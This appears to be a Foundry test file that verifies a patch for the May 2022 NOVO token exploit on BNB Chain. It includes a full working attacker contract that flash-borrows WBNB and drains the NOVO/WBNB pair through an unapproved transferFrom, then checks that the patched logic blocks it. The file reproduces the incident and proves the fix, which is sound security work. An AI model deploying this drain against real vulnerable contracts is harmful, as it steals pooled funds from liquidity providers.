// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the NOVO (BSC, May 2022) transferFrom exploit.
//
// The fix (patch/fix.diff): NOVO.transferFrom re-enables the commented-out block that
// spends allowance[sender][msg.sender] (SafeMath sub, "BEP20: transfer amount exceeds
// allowance"). The patched runtime in patch/runtime/<address>.hex is the patched NOVO
// source compiled with the on-chain contract's exact settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode. The NOVO proxy delegatecalls into that logic address.
//
// Run offline: _shared/run_poc.sh 2022-05-Novo_exp --match-path test/Novo_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function allowance(address owner, address spender) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
}

interface IWBNBLike is IERC20Like {
    function deposit() external payable;
}

interface IPairLike {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function sync() external;
}

interface IRouterLike {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

IPairLike constant FLASH_PAIR = IPairLike(0xEeBc161437FA948AAb99383142564160c92D2974);
IRouterLike constant ROUTER = IRouterLike(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IWBNBLike constant WBNB = IWBNBLike(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20Like constant NOVO = IERC20Like(0x6Fb2020C236BBD5a7DDEb07E14c9298642253333); // proxy
address constant NOVO_LOGIC = 0xa0787DaAD6062349f63b7c228CBFd5d8A3dB08F1; // NOVO implementation
IPairLike constant NOVO_LP = IPairLike(0x128cd0Ae1a0aE7e67419111714155E1B1c6B2D8D); // NOVO/WBNB pair

/// The attack from test/Novo_exp.sol (testExploit + pancakeCall), moved into its own
/// contract (the same code as the Playground's NovoDrain) so it can run against both versions.
contract NovoAttacker {
    uint256 constant BORROW_WBNB = 172 * 1e17;
    uint256 constant DRAIN_NOVO = 113_951_614_762_384_370;
    uint256 constant FEE_WBNB = 4472 * 10e13;

    function run() external {
        bytes memory data = abi.encode(address(FLASH_PAIR), BORROW_WBNB);
        FLASH_PAIR.swap(0, BORROW_WBNB, address(this), data);
    }

    function pancakeCall(address, uint256, uint256 amount1, bytes calldata) external {
        address[] memory path = new address[](2);
        WBNB.approve(address(ROUTER), type(uint256).max);
        path[0] = address(WBNB);
        path[1] = address(NOVO);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            BORROW_WBNB, 1, path, address(this), block.timestamp
        );
        require(NOVO.balanceOf(address(this)) != 0, "Swap Failed");

        // The exploit call: move the pair's NOVO without any approval from the pair.
        NOVO.transferFrom(address(NOVO_LP), address(NOVO), DRAIN_NOVO);
        NOVO_LP.sync();

        NOVO.approve(address(FLASH_PAIR), NOVO.balanceOf(address(this)));
        path[0] = address(NOVO);
        path[1] = address(WBNB);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            NOVO.balanceOf(address(this)), 1, path, address(this), block.timestamp
        );
        require(WBNB.balanceOf(address(this)) > BORROW_WBNB, "Exploit Failed");

        WBNB.transfer(address(FLASH_PAIR), amount1 + FEE_WBNB);
    }

    receive() external payable {}
}

contract NovoPatchTest is Test {
    uint256 constant SEED = 10 ether;
    string constant PATCHED_RUNTIME = "patch/runtime/0xa0787daad6062349f63b7c228cbfd5d8a3db08f1.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 18_225_002);
        vm.label(address(NOVO), "NOVO (proxy)");
        vm.label(NOVO_LOGIC, "NOVO (logic)");
        vm.label(address(NOVO_LP), "NOVO/WBNB pair");
        vm.label(address(FLASH_PAIR), "flash pair");
    }

    function _applyPatch() internal {
        vm.etch(NOVO_LOGIC, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (NovoAttacker attacker) {
        attacker = new NovoAttacker();
        vm.deal(address(this), SEED);
        WBNB.deposit{value: SEED}();
        WBNB.transfer(address(attacker), SEED); // the attacker's 10 WBNB seed
    }

    /// Control: on the original logic the attack drains the pair's NOVO and nets ~248 WBNB.
    function test_vulnerable_exploitDrainsPair() public {
        uint256 lpWbnbBefore = WBNB.balanceOf(address(NOVO_LP));
        NovoAttacker attacker = _deployAttacker();
        attacker.run();
        uint256 profit = WBNB.balanceOf(address(attacker)) - SEED;
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB lost", lpWbnbBefore - WBNB.balanceOf(address(NOVO_LP)), 18);
        assertGt(profit, 248 ether, "vulnerable NOVO should let the attacker net ~248 WBNB");
    }

    /// Patched: the same attack reverts at the unapproved transferFrom; the pair keeps everything.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 lpNovoBefore = NOVO.balanceOf(address(NOVO_LP));
        uint256 lpWbnbBefore = WBNB.balanceOf(address(NOVO_LP));
        NovoAttacker attacker = _deployAttacker();
        assertEq(NOVO.allowance(address(NOVO_LP), address(attacker)), 0, "pair never approved the attacker");

        vm.expectRevert(bytes("BEP20: transfer amount exceeds allowance"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair NOVO", NOVO.balanceOf(address(NOVO_LP)), 9);
        emit log_named_decimal_uint("patched: pair WBNB", WBNB.balanceOf(address(NOVO_LP)), 18);
        assertEq(WBNB.balanceOf(address(attacker)), SEED, "attacker keeps only its seed");
        assertEq(NOVO.balanceOf(address(NOVO_LP)), lpNovoBefore, "pair NOVO untouched");
        assertEq(WBNB.balanceOf(address(NOVO_LP)), lpWbnbBefore, "pair WBNB untouched");
    }

    function _buyNovo(address to, uint256 wbnbIn) internal returns (uint256 got) {
        vm.deal(address(this), wbnbIn);
        WBNB.deposit{value: wbnbIn}();
        WBNB.approve(address(ROUTER), wbnbIn);
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(NOVO);
        uint256 before = NOVO.balanceOf(to);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(wbnbIn, 1, path, to, block.timestamp);
        got = NOVO.balanceOf(to) - before;
    }

    /// The patched transferFrom spends an approval: an approved spender can move up to the
    /// allowance (and it is decremented), anyone else is rejected.
    function test_patched_transferFromSpendsAllowance() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        address carol = makeAddr("carol");
        uint256 bought = _buyNovo(alice, 1 ether);
        assertGt(bought, 0, "alice bought NOVO");

        uint256 amount = bought / 4;
        vm.prank(alice);
        NOVO.approve(bob, 2 * amount);

        vm.prank(bob);
        NOVO.transferFrom(alice, carol, amount);
        assertEq(NOVO.allowance(alice, bob), amount, "allowance decremented by the amount");
        assertGt(NOVO.balanceOf(carol), 0, "carol received NOVO");
        assertLt(NOVO.balanceOf(alice), bought, "alice was debited");
        emit log_named_decimal_uint("patched: carol received NOVO", NOVO.balanceOf(carol), 9);

        vm.prank(bob);
        vm.expectRevert(bytes("BEP20: transfer amount exceeds allowance"));
        NOVO.transferFrom(alice, carol, amount + 1); // more than what is left

        vm.prank(carol);
        vm.expectRevert(bytes("BEP20: transfer amount exceeds allowance"));
        NOVO.transferFrom(alice, carol, 1); // never approved
    }

    /// A normal sell through the router still works: the router's transferFrom is covered by
    /// the seller's approval, and NOVO's own swap-and-liquify (which approves the router
    /// itself) keeps working.
    function test_patched_sellThroughRouterStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 bought = _buyNovo(alice, 1 ether);

        address[] memory path = new address[](2);
        path[0] = address(NOVO);
        path[1] = address(WBNB);
        uint256 sell = bought / 2;
        vm.startPrank(alice);
        NOVO.approve(address(ROUTER), sell);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(sell, 1, path, alice, block.timestamp);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: alice sold NOVO", sell, 9);
        emit log_named_decimal_uint("patched: alice received WBNB", WBNB.balanceOf(alice), 18);
        assertGt(WBNB.balanceOf(alice), 0, "sell paid out WBNB");
        assertEq(NOVO.allowance(alice, address(ROUTER)), 0, "router spent exactly the approval");
    }

    receive() external payable {}
}
